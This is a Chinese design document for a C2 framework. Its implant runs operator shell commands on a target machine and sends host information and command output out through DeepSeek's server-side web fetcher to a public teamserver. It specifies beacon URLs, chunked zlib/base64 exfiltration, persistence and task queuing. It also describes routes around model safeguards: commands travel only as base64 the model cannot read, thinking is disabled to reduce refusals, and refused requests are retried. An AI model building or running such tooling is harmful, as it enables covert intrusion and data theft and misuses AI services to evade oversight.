# 架构与流程

## 1. 拓扑与信任边界

```
┌──────────────┐   HTTPS POST /anthropic/v1/messages   ┌──────────────────────┐
│   implant    │ ─────────────────────────────────────> │  DeepSeek 推理服务    │
│ (客户机侧)    │ <────── SSE(模型文字 + tool 元数据) ──── │  模型 + 服务端工具     │
└──────────────┘                                        └──────────┬───────────┘
                                                                    │ 服务端抓取器出网
                                                                    │ GET (只有 GET)
                                                                    ▼
┌──────────────┐   HTTP /op/* (直接连)              ┌──────────────────────────┐
│    tsctl     │ ─────────────────────────────────> │  teamserver (公网可达)    │
│  (操作端)     │ <───────────────── JSON ────────── │  sessions/tasks/results  │
└──────────────┘                                    └──────────────────────────┘
```

三类主体职责：

| 主体 | 位置 | 能做什么 | 不能做什么 |
|---|---|---|---|
| `implant` | 目标客户机 | 主动出站访问 `api.deepseek.com`；本地执行命令、压缩/分片/加解密与状态持久化 | 不直接连接 teamserver（只由 DeepSeek 抓取器去访问 teamserver）；收不到任何入站连接 |
| DeepSeek 服务端 | DeepSeek 云 | 运行模型；代替客户端发起 web 抓取（GET）；把抓到的正文放进模型上下文；把结果元数据通过 SSE 返回 | 不把网页正文返回给客户端（正文加密在 `signature`）；不能写入/回调客户机；不能充当持久化信箱 |
| `teamserver` | 公网可达地址（VPS/隧道/Serverless） | 接收抓取器 GET beacon；持久化 session/任务/结果；给 `tsctl` 提供 `/op/*` 管理接口；返回 **HTTP 201** 正文携带任务 | 不能被 implant 直接访问；不能主动连接任何一方 |

**关键事实：目标侧（teamserver 侧）看到的所有请求都来自 DeepSeek 抓取器出口 IP，而不是 implant 所在网络。** 实测抓取器：
- User-Agent：`Mozilla/5.0 (X11; Linux x86_64; rv:162.0) Gecko/20100101 Firefox/162.0`
- 出口位置：经隧道转发的来源头观测为 CN 地区云服务商出口
- 方法：仅 GET；跟随 302 重定向；不向模型/客户端暴露 HTTP 状态码与响应头

## 2. 上线流程（自动注册）

1. 操作者在公网启动 `teamserver`（如 `--port 8899`，可前挂 隧道客户端/反代）。
2. 操作者在客户机执行：

   ```bash
   export DEEPSEEK_API_KEY=sk-...
   ./bin/implant --server https://<teamserver 公网地址>
   ```

3. `implant`：
   - 首次运行生成 8 字符 cid（如 `a1b2c3d4`）并写入本地 `--state` 文件，**重启沿用同一 cid**，seq 也续接；
   - 第一个 beacon URL 附带 `h=<b64url(HostInfo JSON)>`：
     `{"hostname","user","os","arch","pid","cwd","runtime","interval","implant":"v2-go"}`
   - 之后每 `--register-every`（默认 12）个 beacon 重报一次主机信息。
4. DeepSeek 抓取器 GET 到 `teamserver /c2?...&h=...`，teamserver 在 `sessions.json` 中新建/更新 session（`first_seen/last_seen/beacons/host/registered_at`）。
5. 无任务时 teamserver 返回 HTTP 201，正文 `BEGIN:<base64({})>:END`，模型转述为空任务，implant 本轮空闲。

> `--cid` 可选。不传 = 自动上线；传了 = 强制指定身份（迁移/复用身份用）。

## 3. 轮询与任务下发流程（每个 cycle）

一个 cycle 对应一次（大输出时可并发多个）DeepSeek chat 请求：

```
implant 主循环
  ├─ 1. 若 PendingTask 非空 → 执行 → 输出压缩/分片入队 → PendingTask 清空
  ├─ 2. 从本地队列 peek 最多 --parallel 个待上传分片（无分片则构造 1 个空 beacon）
  ├─ 3. 为每个分片生成 URL（各自独立一次 chat 请求，并发执行）
  │       GET <server>/c2?i=<cid>&s=<seq>[&rid&c&n&d&t[&z=1]]
  ├─ 4. 每个请求内部：POST DeepSeek → SSE 流式读取 → 提取模型代码块中的 base64
  ├─ 5. 抓取成功（fetch 已到达 teamserver）才 consumeChunk；失败的保留重发
  ├─ 6. 解析返回 JSON：有 id 即任务 → seq 校验 → 去重(History) → 立即执行
  └─ 7. 有活干不 sleep；全部空闲才 sleep --interval 秒（默认 2s）
```

teamserver 侧 `/c2` 处理顺序（同一把互斥锁内）：

1. 写 `beacons.jsonl`（审计/调试）。
2. 更新 session 心跳；解析 `h` 更新 host 信息。
3. 上传分片组装：`uploads.json[rid]` 收齐 `0..n-1` → 拼接 base64url → 解码 → `z=1` 时 zlib 解压 → 写 `results.jsonl` → 对应 `task_id` 标记 `done`。
4. 任务重投：状态为 `delivered` 且超过 `--timeout`（默认 300s）无结果 → 回到 `queued`，`requeues++`。
5. 下发：仅当该 session **没有 in-flight 任务** 时，取队列最前面的 `queued` → `delivered`，返回 `{"id","cmd","s":<beacon seq>}`；否则返回 `{}`。
6. 响应 HTTP **201**，正文 `BEGIN:<base64(JSON)>:END`。

## 4. 结果回传流程

1. `implant` 执行 shell 命令（`sh -c` / Windows `cmd /C`，`--timeout` 超时杀进程），收集 stdout/stderr，末尾追加 `[rc=.. dur=..s]` 元信息。
2. 输出 >64 字节时先 `zlib` 压缩，能压小才用（URL 带 `z=1`）。
3. 编码为 base64url，按 450 字符切片；每片作为一次 beacon 的 `d` 参数，带 `rid`（本次结果 id）、`c`（片下标）、`n`（总片数）、`t`（task id）。
4. 默认并发 3 片（`--parallel`）；teamserver 按 `rid/c` 归位，集齐后解压还原。
5. 分片只有在对应请求确认抓取到达 teamserver（`web_fetch_tool_result` 为成功或至少 fetch 已发生）后才从本地 `Pending` 移除；模型拒答/API 错则下一轮重发同一片（teamserver 幂等覆盖同 `rid/c`）。
6. 任务结果到齐 → `tasks.json` 中该任务 `done`，`tsctl --exec` 轮询到 `done` 后取 `/op/results?i=<cid>&t=<taskid>` 打印输出。

## 5. 为什么必须存在 teamserver，`--server` 是什么

**`--server` 不是 implant 要直连的地址，而是让 DeepSeek 抓取器去 GET 的 URL。**

- DeepSeek fetch 的发起方是 DeepSeek 服务端，implant 无法让它反向访问自己（implant 在内网/NAT 后），也不能通过 fetch 把数据推给 implant；
- chat API 每次请求无共享状态，模型不能在“操作者的对话”和“implant 的请求”之间记忆或转发消息；
- server tool 只有读能力（search / read_url），没有向客户端写数据或回调的通道；
- 因此任务存储、结果回收必须由一个双方都能触达的**外部 HTTP 状态端点**完成——这就是 teamserver。它可以是 VPS、Serverless/云函数或固定域名的托管服务。

## 6. 数据是否经过模型

- **抓取器不把正文交给客户端**：SSE 的 `web_fetch_tool_result` 中 `document.source.data` 恒为 `""`，正文加密在 `signature`，客户端无法解密；
- 客户端能看到明文的是元数据：`url/title/published_at/kind/error_code/signature`（以及搜索场景的 `snippet` 列表）；
- 所以上下行数据都要经过模型“原样抄写”：上行模型把 URL 作为 tool 入参生成（query 里是 base64），下行模型把正文中的 `BEGIN:..:END` base64 抄进代码块；
- 模型只看到 base64 密文，不接触明文命令语义；解码/执行/压缩均在 implant 本地完成；提示词要求“原样复制、不要解释”，并显式 `thinking: disabled` 减少拒答与延迟。

## 7. 持久化模型

**teamserver**（目录 `--state`，默认 `./state`）：
- `sessions.json` — session 记录与主机信息
- `tasks.json` — 每个 cid 的任务数组（queued/delivered/done + 时间戳/requeues）
- `uploads.json` — 未完成的分片组装状态（含 enc=z 标记）
- `results.jsonl` — 追加式回传结果（`task_id/rid/seq/len/wire_len/text`）
- `beacons.jsonl` / `errors.jsonl` — 审计与错误日志
- 全部 JSON 文件通过“临时文件 + rename”原子写；teamserver 重启后 session/任务/结果/未完成分片都在，可继续离线投递任务。

**implant**（`--state`，默认 `.implant_state.json`）：
- `cid/seq`（重启续接，避免重号）
- `queues`（待上传分片的 rid/tid/chunks/enc/pending）
- `pending_task`
- `history`（最近 100 个已执行 task_id → 原始输出 base64，用于重投去重与重发）
- `beacons_since_register`

## 8. 操作端与离线管理

`tsctl` 直接访问 teamserver 的 `/op/*`，不经过 DeepSeek：
- `--list`：所有 session、在线状态（`max(--online-window, interval*4)` 内视为在线）、主机信息、任务计数
- `--exec "<cmd>"`：投递 + 默认每 0.5s 轮询至 `done` 并打印输出（`--wait` 可调，`--nowait` 立即返回）
- `--tasks` / `--results [--task id]`
- 即使 implant 离线，任务也会持久化排队；implant 重新上线后按队列顺序领取执行。

## 9. 关键设计取舍

| 取舍 | 选择 | 原因 |
|---|---|---|
| HTTP 状态码 | 201 而非 200/4xx | 抓取器只在 2xx 时把正文送进模型；非 2xx 只给 error_code 拿不到正文；换非 200 语义上不算“成功抓取”，虽然 chat 路径计费仍按 token |
| 数据编码 | base64url + 代码块原样复制 | 抓取正文不可直达客户端，只能经模型转述；base64 字符集安全、可校验、可重试 |
| 分片大小 | 450 字符 b64/URL 总长 ≤ ~560 | 实测 URL ≤ ~505–560 字符模型可精确复制；>1000 会被截断成 497 字符 |
| 并发上传 | `--parallel 3` | 单 URL 输出长导致模型生成 tool 入参耗时，并发压缩总时延；每片独立请求避免多 URL 被模型改写 |
| 压缩 | zlib（URL `z=1`） | 文本类输出体积常降 50%+，减少分片数与请求数 |
| 重试/去重 | 本地 pending + History 去重 + 服务端超时重投 | 模型可能拒答/截断/漏转发，必须幂等且不重复执行 |
| thinking | 显式 `{"type":"disabled"}` | 默认开启 thinking，实测单次慢 1–5s 且多消耗 75–360 thinking tokens |
| 轮询 | 空闲才 sleep（默认 2s） | 有分片/任务时连续执行，避免每片之间白等 2s |
